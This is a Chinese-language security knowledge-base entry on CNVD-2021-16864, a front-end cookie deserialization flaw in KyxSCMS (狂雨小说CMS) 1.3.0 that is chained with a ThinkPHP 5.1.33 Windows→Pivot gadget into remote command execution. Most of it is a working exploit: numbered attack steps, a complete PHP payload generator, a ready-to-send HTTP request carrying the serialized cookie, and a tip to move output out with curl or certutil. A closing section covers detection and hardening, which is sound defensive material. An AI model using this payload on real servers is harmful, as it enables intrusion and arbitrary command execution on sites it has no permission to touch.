---
id: web-php-deserialization-kyxscms-cookie-read-log-unserialize-thinkphp51-rce
title: 狂雨小说CMS 前台 Cookie lf_read_log 反序列化 RCE（CNVD-2021-16864）：/user/recentread 读取即 unserialize，套 ThinkPHP 5.1.33 withAttr 链
type: scenario
domain: web
path: web/php/deserialization
technique: kyxscms-cookie-read-log-unserialize-thinkphp51-pop-chain
tags:
- web
- php
- deserialization
- thinkphp
- kyxscms
- cms
- cookie
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V901
  verified_at: '2026-11-17T11:43:28+08:00'
  notes: 已对照原文与图1-7核对：CNVD-2021-16864（2021-04-14 高危，图1）、官网最新版1.3.0复现环境、php think version v5.1.33 LTS（图4）、Recentread 控制器 index()->lists()（图6）、model/Recentread.php 第23/32/47/57行 unserialize(Cookie::get('read_log'))/array_reverse（图5、7）、lf_ 前缀、GET /user/recentread 携带 lf_read_log 后响应 array_reverse 报错+demo\administrator（图3）均吻合；exp 的 Windows->Pivot withAttr=system/data=whoami 与原文一致。原文只给出 1.3.0/TP5.1.33 复现环境未给受影响区间，留空合理。与 thinkphp51-windows-pivot 链卡、kitecms phar 入口卡为不同入口/不同链，保留并列。未实测。
url: /docs/web/php/deserialization/web-php-deserialization-kyxscms-cookie-read-log-unserialize-thinkphp51-rce/
draft: false
kb_aliases:
- CNVD-2021-16864
- 狂雨CMS 前台 RCE
- KyxSCMS 反序列化
- lf_read_log cookie
- /user/recentread 反序列化
- ThinkPHP 5.1.33 反序列化
---

## 一句话结论

狂雨小说CMS（KyxSCMS）前台接口 `/user/recentread` 会把 Cookie `lf_read_log` 的值直接 `unserialize`，任意注册用户可把 ThinkPHP 5.1.33 的 `think\process\pipes\Windows` → `think\model\Pivot`（`withAttr` 设为 `system`）反序列化 payload 塞进该 cookie，服务端反序列化时触发 `system(<命令>)`，实现前台命令执行。

## 原理

- **危险入口**：KyxSCMS 的 `application/user/model/Recentread.php` 中 `lists()` 从 Cookie 读取 `read_log`：`$data = Cookie::get('read_log'); if ($data) { $data = array_reverse(unserialize($data), true); ... }`。源码中还有多处 `unserialize(Cookie::get('read_log'))`，说明这是一个刻意持久化在 cookie 里的数据结构，但对内容没有任何签名/类型校验。
- **Cookie 前缀**：CMS 配置了 cookie 前缀 `lf_`，所以实际键名为 `lf_read_log`；攻击请求中保留正常登录 cookie（`lf_user_auth` 等），额外加 `lf_read_log=<urlencode(序列化串)>` 即可。
- **路由链**：访问 `/user/recentread` → `app\user\controller\Recentread::index()` → `model('recentread')->lists()` → 触发上述 `unserialize`。
- **为什么能 RCE**：ThinkPHP 5.1.33 自带 POP 链——`think\process\pipes\Windows::__destruct` 遍历 `files` 并触发其 `__toString`；`Pivot`（继承 `Model`）的 `__toString` 走 `toArray()` → `getAttr()`，当 `withAttr` 数组中配置的键对应 `data` 中的值会被当作**变量函数**调用。构造 `withAttr = ['lin' => 'system']`、`data = ['lin' => 'whoami']`，即执行 `system('whoami')`。
- **实测现象**：返回页面出现 ThinkPHP 5.1.33 报错 `array_reverse() expects parameter 1 to be array, object given`，同时响应中出现命令输出（`demo\administrator`，即 `whoami` 结果），说明链在对象销毁阶段执行、命令输出写入了响应。

## 触发条件

- 目标为狂雨小说CMS 1.3.0（原文实测，内置 ThinkPHP 5.1.33）等使用同款 Cookie 反序列化代码的版本；原文未给明确受影响区间。
- 前台开放注册且攻击者可登录普通用户（获取正常会话 cookie；`lf_` 前缀与站点配置一致）。
- `/user/recentread` 路由可达，服务端未禁用 `system` 等函数。
- 请求可携带自定义 Cookie（部分 WAF 需绕过 `O%3A`/`think%5C` 等序列化特征）。

## 利用步骤

1. 在目标前台注册用户并登录。
2. 运行下方 PHP exp：修改 `data` 中 `lin` 的值为要执行的命令，生成 urlencode 后的 payload。
3. 抓取带登录态的正常请求，在 Cookie 中追加 `lf_read_log=<payload>`（保留 `lf_user_auth`、`lf_user_auth_sign` 等原值）。
4. 发送 `GET /user/recentread`，命令输出随响应返回（可能伴随 `array_reverse()` 警告）。
5. 需要稳定回显时把命令改为写文件/外带（如 `curl`、`certutil`）再验证。

## PoC

生成 payload 的 PHP 脚本（原文 exp，命令在 `data` 中调整）：

```php
<?php
namespace think\process\pipes {
    class Windows {
        private $files;
        public function __construct($files) { $this->files = [$files]; }
    }
}
namespace think\model\concern {
    trait Conversion {}
    trait Attribute {
        private $data;
        private $withAttr = ["lin" => "system"];
        public function get() { $this->data = ["lin" => "whoami"]; }
    }
}
namespace think {
    abstract class Model { use model\concern\Attribute; use model\concern\Conversion; }
}
namespace think\model {
    use think\Model;
    class Pivot extends Model {
        public function __construct() { $this->get(); }
    }
}
namespace {
    $conver = new think\model\Pivot();
    $payload = new think\process\pipes\Windows($conver);
    echo urlencode(serialize($payload));
}
```

请求示例：

```http
GET /user/recentread HTTP/1.1
Host: target
Cookie: lf_user_auth=think%3A%7B%22uid%22%3A%221%22...; lf_user_auth_sign=<原值>; lf_read_log=O%3A27%3A%22think%5Cprocess%5Cpipes%5CWindows%22%3A1%3A%7Bs%3A34%3A%22%00think%5Cprocess%5Cpipes%5CWindows%00files%22%3Ba%3A1%3A%7Bi%3A0%3BO%3A17%3A%22think%5Cmodel%5CPivot%22%3A2%3A%7Bs%3A17%3A%22%00think%5CModel%00data%22%3Ba%3A1%3A%7Bs%3A3%3A%22lin%22%3Bs%3A6%3A%22whoami%22%3B%7Ds%3A21%3A%22%00think%5CModel%00withAttr%22%3Ba%3A1%3A%7Bs%3A3%3A%22lin%22%3Bs%3A6%3A%22system%22%3B%7D%7D%7D%7D
```

## 变体与关联

- 所用 gadget 链本身见 [[web-php-deserialization-thinkphp51-windows-pivot-withattr-closure-rce]]（Windows→Pivot withAttr 变量函数）；同链的 PHAR 投递入口见 [[web-php-deserialization-kitecms-phar-is-dir-upload-path-thinkphp5-rce]]。
- 同 CMS 另一面：前台认证 Cookie 的 `data_auth_sign` 不含密钥可伪造，见 [[web-generic-auth-kyxscms-cookie-data-auth-sign-forgery]]。
- 变体：`Recentread.php` 中 `read_log` 多处 `unserialize`（列表/删除等分支）均可作为触发点；cookie 名随 CMS 前缀配置变化（默认 `lf_`）。
- 变体：同一 payload 可改 `withAttr` 为其他函数（如 `assert`、`call_user_func`）或换用该框架其他 POP 链。

## 检测与防御

- 代码层：杜绝把 Cookie 等客户端数据直接 `unserialize`；改为 JSON 解析并对内容做签名/白名单，或使用 `unserialize(..., ['allowed_classes' => false])`。
- 版本层：升级 CMS 与 ThinkPHP 到修复版本；无法升级时移除/鉴权 `/user/recentread` 等可疑路由。
- 流量检测：Cookie 中出现 `lf_read_log` 且值含 `%00think%5C`、`O%3A`、`Windows`、`withAttr`、`system` 等序列化特征；`/user/recentread` 请求伴随 `array_reverse()` 报错。
- 主机层：PHP 禁用 `system/exec/passthru` 等函数、进程降权，监控 Web 进程异常子进程与外联。
